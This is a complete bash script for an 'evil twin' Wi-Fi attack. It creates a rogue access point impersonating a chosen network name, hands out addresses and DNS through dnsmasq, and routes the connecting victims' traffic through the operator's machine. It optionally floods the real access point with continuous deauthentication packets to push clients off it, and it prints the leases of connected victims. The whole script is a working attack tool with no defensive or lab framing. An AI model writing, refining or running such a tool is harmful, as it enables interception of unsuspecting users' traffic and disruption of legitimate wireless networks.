#!/bin/bash
# Complete Evil-Twin Script - All-in-One

set -e

if [[ $EUID -ne 0 ]]; then
    echo "This script must be run as root"
    exit 1
fi

# Colors
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
NC='\033[0m' # No Color

# Variables
AP_IFACE="wlan1"
INET_IFACE="wlan0"
VIRT_IFACE="at0"
ROUTER_IP="192.168.66.1"
DHCP_RANGE="192.168.66.10,192.168.66.250"

# Trap for cleanup
cleanup() {
    echo -e "\n${YELLOW}[*] Cleaning up...${NC}"
    
    # Kill all processes
    pkill -f airbase-ng 2>/dev/null || true
    pkill -f dnsmasq 2>/dev/null || true
    pkill -f aireplay-ng 2>/dev/null || true
    pkill -f dhclient 2>/dev/null || true
    
    # Stop monitor mode
    airmon-ng stop "${AP_IFACE}mon" 2>/dev/null || true
    airmon-ng stop "$AP_IFACE" 2>/dev/null || true
    
    # Remove virtual interface
    ifconfig "$VIRT_IFACE" down 2>/dev/null || true
    
    # Clear iptables
    iptables -t nat -F 2>/dev/null || true
    iptables -F 2>/dev/null || true
    
    # Restart NetworkManager for wlan1 only
    nmcli device connect "$AP_IFACE" 2>/dev/null || true
    
    # Restart wlan0 connection
    reconnect_internet
    
    # Remove temp files
    rm -f /tmp/evil-dhcp.conf 2>/dev/null || true
    
    echo -e "${GREEN}[*] Cleanup complete!${NC}"
    exit 0
}

trap cleanup INT TERM EXIT

# Function to reconnect Internet
reconnect_internet() {
    echo -e "${YELLOW}[*] Reconnecting $INET_IFACE to Internet...${NC}"
    
    # Try different methods to get Internet back
    ifconfig "$INET_IFACE" up 2>/dev/null || true
    
    # Method 1: Try dhclient
    timeout 10 dhclient "$INET_IFACE" 2>/dev/null || true
    
    # Method 2: Try to reconnect via NetworkManager
    if command -v nmcli &> /dev/null; then
        # Check if we're connected to a WiFi network
        if ! nmcli -t -f DEVICE,CONNECTION dev | grep -q "^${INET_IFACE}:"; then
            echo -e "${YELLOW}[*] Trying to reconnect to WiFi on $INET_IFACE...${NC}"
            # Scan for networks
            nmcli dev wifi rescan 2>/dev/null || true
            sleep 2
            # Try to reconnect to previous network
            nmcli dev connect "$INET_IFACE" 2>/dev/null || true
        fi
    fi
    
    # Wait a bit and check
    sleep 3
    
    # Check if we have Internet
    if ifconfig "$INET_IFACE" | grep -q "inet "; then
        echo -e "${GREEN}[+] $INET_IFACE has IP address${NC}"
    else
        echo -e "${RED}[!] $INET_IFACE has no IP. You may need to reconnect manually.${NC}"
        echo -e "${YELLOW}Run: sudo nmcli dev wifi connect 'YourNetwork' password 'YourPassword'${NC}"
    fi
}

# Function to setup monitor mode
setup_monitor_mode() {
    echo -e "${YELLOW}[1] Setting up monitor mode on $AP_IFACE...${NC}"
    
    # Kill interfering processes but NOT NetworkManager
    echo -e "${YELLOW}[*] Stopping interfering processes...${NC}"
    
    # Create a list of processes to kill (only those using wlan1)
    for pid in $(lsof -t /sys/class/net/$AP_IFACE 2>/dev/null); do
        pname=$(ps -p $pid -o comm= 2>/dev/null)
        if [[ "$pname" != "NetworkManager" ]] && [[ "$pname" != "nmcli" ]]; then
            echo "  Killing $pname (PID: $pid)"
            kill -9 $pid 2>/dev/null || true
        fi
    done
    
    # Also check airmon-ng's list
    airmon-ng check $AP_IFACE 2>/dev/null | tail -n +4 | while read line; do
        pid=$(echo $line | awk '{print $1}')
        pname=$(echo $line | awk '{print $2}')
        if [[ "$pname" != "NetworkManager" ]] && [[ -n "$pid" ]] && [[ "$pid" != "PID" ]]; then
            echo "  Killing $pname (PID: $pid)"
            kill -9 $pid 2>/dev/null || true
        fi
    done
    
    # Disable wlan1 in NetworkManager
    nmcli device disconnect $AP_IFACE 2>/dev/null || true
    
    # Put interface down
    ifconfig $AP_IFACE down 2>/dev/null || true
    
    # Set monitor mode
    echo -e "${YELLOW}[*] Starting monitor mode...${NC}"
    
    # Try multiple methods
    if iwconfig $AP_IFACE mode monitor 2>/dev/null; then
        echo -e "${GREEN}[+] Monitor mode set with iwconfig${NC}"
        MON_IFACE=$AP_IFACE
    elif airmon-ng start $AP_IFACE >/dev/null 2>&1; then
        sleep 2
        # Check which monitor interface was created
        if iwconfig 2>/dev/null | grep -q "${AP_IFACE}mon"; then
            MON_IFACE="${AP_IFACE}mon"
            echo -e "${GREEN}[+] Monitor interface: $MON_IFACE${NC}"
        elif iwconfig 2>/dev/null | grep -q "mon0"; then
            MON_IFACE="mon0"
            echo -e "${GREEN}[+] Monitor interface: $MON_IFACE${NC}"
        else
            echo -e "${RED}[!] Could not determine monitor interface${NC}"
            return 1
        fi
    else
        echo -e "${RED}[!] Failed to set monitor mode${NC}"
        return 1
    fi
    
    # Bring monitor interface up
    ifconfig $MON_IFACE up 2>/dev/null || true
    
    echo $MON_IFACE
}

# Main script
echo -e "${GREEN}"
echo "╔═══════════════════════════════════════╗"
echo "║        EVIL TWIN ATTACK SCRIPT        ║"
echo "╚═══════════════════════════════════════╝${NC}"
echo ""

# Get target info
read -p "Target ESSID to impersonate: " TARGET_ESSID
read -p "Channel (1-14): " CHANNEL

# First, ensure Internet connection is stable
echo -e "${YELLOW}[*] Checking Internet connection on $INET_IFACE...${NC}"
reconnect_internet

# Setup monitor mode
MON_IFACE=$(setup_monitor_mode)
if [[ -z "$MON_IFACE" ]]; then
    echo -e "${RED}[!] Failed to setup monitor mode. Exiting.${NC}"
    exit 1
fi

# Start rogue AP
echo -e "${YELLOW}[2] Starting rogue AP: '$TARGET_ESSID' on channel $CHANNEL...${NC}"
airbase-ng -e "$TARGET_ESSID" -c "$CHANNEL" "$MON_IFACE" &
AP_PID=$!

# Wait for at0 interface
echo -e "${YELLOW}[*] Waiting for virtual interface to be created...${NC}"
for i in {1..15}; do
    if ifconfig | grep -q "$VIRT_IFACE"; then
        echo -e "${GREEN}[+] $VIRT_IFACE interface created${NC}"
        break
    fi
    if [[ $i -eq 15 ]]; then
        echo -e "${RED}[!] $VIRT_IFACE not created. Trying to create manually...${NC}"
        # Try to create manually
        ip tuntap add dev "$VIRT_IFACE" mode tap 2>/dev/null || true
        ifconfig "$VIRT_IFACE" up 2>/dev/null || true
    fi
    sleep 1
done

# Configure virtual interface
echo -e "${YELLOW}[3] Configuring network...${NC}"
ifconfig "$VIRT_IFACE" "$ROUTER_IP" netmask 255.255.255.0 up

# Start DHCP server
echo -e "${YELLOW}[4] Starting DHCP server...${NC}"
cat > /tmp/evil-dhcp.conf << EOF
interface=$VIRT_IFACE
dhcp-range=$DHCP_RANGE,12h
dhcp-option=3,$ROUTER_IP
dhcp-option=6,$ROUTER_IP
dhcp-authoritative
log-dhcp
EOF

dnsmasq -C /tmp/evil-dhcp.conf -d &
DNS_PID=$!
sleep 2

# Setup NAT and forwarding
echo -e "${YELLOW}[5] Setting up NAT and IP forwarding...${NC}"
echo 1 > /proc/sys/net/ipv4/ip_forward

# Clear existing rules
iptables -t nat -F
iptables -F

# Add NAT rules
iptables -t nat -A POSTROUTING -o "$INET_IFACE" -j MASQUERADE
iptables -A FORWARD -i "$VIRT_IFACE" -o "$INET_IFACE" -j ACCEPT
iptables -A FORWARD -i "$INET_IFACE" -o "$VIRT_IFACE" -m state --state RELATED,ESTABLISHED -j ACCEPT

# Ask about deauth
echo ""
read -p "Do you want to deauth clients from real AP? (y/n): " DEAUTH_CHOICE
if [[ $DEAUTH_CHOICE == "y" || $DEAUTH_CHOICE == "Y" ]]; then
    read -p "Enter real AP BSSID (MAC address): " REAL_BSSID
    echo -e "${YELLOW}[*] Starting deauth attack...${NC}"
    aireplay-ng -0 0 -a "$REAL_BSSID" "$MON_IFACE" &
    DEAUTH_PID=$!
fi

# Display status
echo -e "\n${GREEN}════════════════════════════════════════${NC}"
echo -e "${GREEN}[+] EVIL TWIN IS RUNNING!${NC}"
echo -e "${GREEN}════════════════════════════════════════${NC}"
echo -e "Target ESSID: ${YELLOW}$TARGET_ESSID${NC}"
echo -e "Gateway IP: ${YELLOW}$ROUTER_IP${NC}"
echo -e "DHCP Range: ${YELLOW}$DHCP_RANGE${NC}"
echo -e "Monitor Interface: ${YELLOW}$MON_IFACE${NC}"
echo -e "Virtual Interface: ${YELLOW}$VIRT_IFACE${NC}"
echo ""

# Check Internet status
echo -e "${YELLOW}[*] Checking Internet connectivity...${NC}"
if ping -c 2 -I "$INET_IFACE" 8.8.8.8 &>/dev/null; then
    echo -e "${GREEN}[+] Internet connection is active on $INET_IFACE${NC}"
else
    echo -e "${RED}[!] No Internet on $INET_IFACE. Trying to reconnect...${NC}"
    reconnect_internet
fi

echo ""
echo -e "${YELLOW}========================================${NC}"
echo -e "${YELLOW}Victims connecting to '$TARGET_ESSID' will:${NC}"
echo -e "1. Get IP from ${ROUTER_IP}"
echo -e "2. Have Internet through your $INET_IFACE"
echo -e "3. All traffic goes through your machine"
echo -e "${YELLOW}========================================${NC}"
echo ""
echo -e "${RED}Press Ctrl+C to stop everything${NC}"
echo ""

# Monitor and maintain connection
while true; do
    # Periodically check Internet connection
    if ! ping -c 1 -I "$INET_IFACE" 8.8.8.8 &>/dev/null; then
        echo -e "${YELLOW}[!] Internet connection lost. Reconnecting...${NC}"
        reconnect_internet
    fi
    
    # Show connected clients (if any)
    if [[ -f /var/lib/misc/dnsmasq.leases ]]; then
        CLIENT_COUNT=$(wc -l < /var/lib/misc/dnsmasq.leases)
        if [[ $CLIENT_COUNT -gt 0 ]]; then
            echo -e "${GREEN}[+] $CLIENT_COUNT client(s) connected${NC}"
            cat /var/lib/misc/dnsmasq.leases
        fi
    fi
    
    sleep 10
done